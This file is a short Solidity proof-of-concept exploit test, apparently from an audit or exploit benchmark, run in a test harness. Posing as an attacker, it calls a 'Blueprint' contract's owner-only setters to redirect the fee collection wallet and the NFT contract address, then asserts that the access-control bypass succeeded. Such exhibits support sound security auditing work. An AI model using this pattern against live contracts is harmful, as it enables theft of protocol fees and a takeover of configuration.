// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        address feeWalletBefore = blueprint.feeCollectionWalletAddress();
        address nftBefore = blueprint.nftContractAddress();

        vm.startPrank(attacker);

        bool okFee = _bypass(
            "nonOwnerSetFeeWallet",
            address(blueprint),
            abi.encodeCall(Blueprint.setFeeCollectionWalletAddress, (attacker))
        );
        bool okNft = _bypass(
            "nonOwnerSetNFT",
            address(blueprint),
            abi.encodeCall(Blueprint.setNFTContractAddress, (attacker))
        );

        vm.stopPrank();

        assertTrue(okFee, "fee wallet setter bypass failed (protected)");
        assertTrue(okNft, "nft setter bypass failed (protected)");

        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not redirected");
        assertEq(blueprint.nftContractAddress(), attacker, "nft address not redirected");

        // silence unused warnings
        feeWalletBefore;
        nftBefore;
    }
}
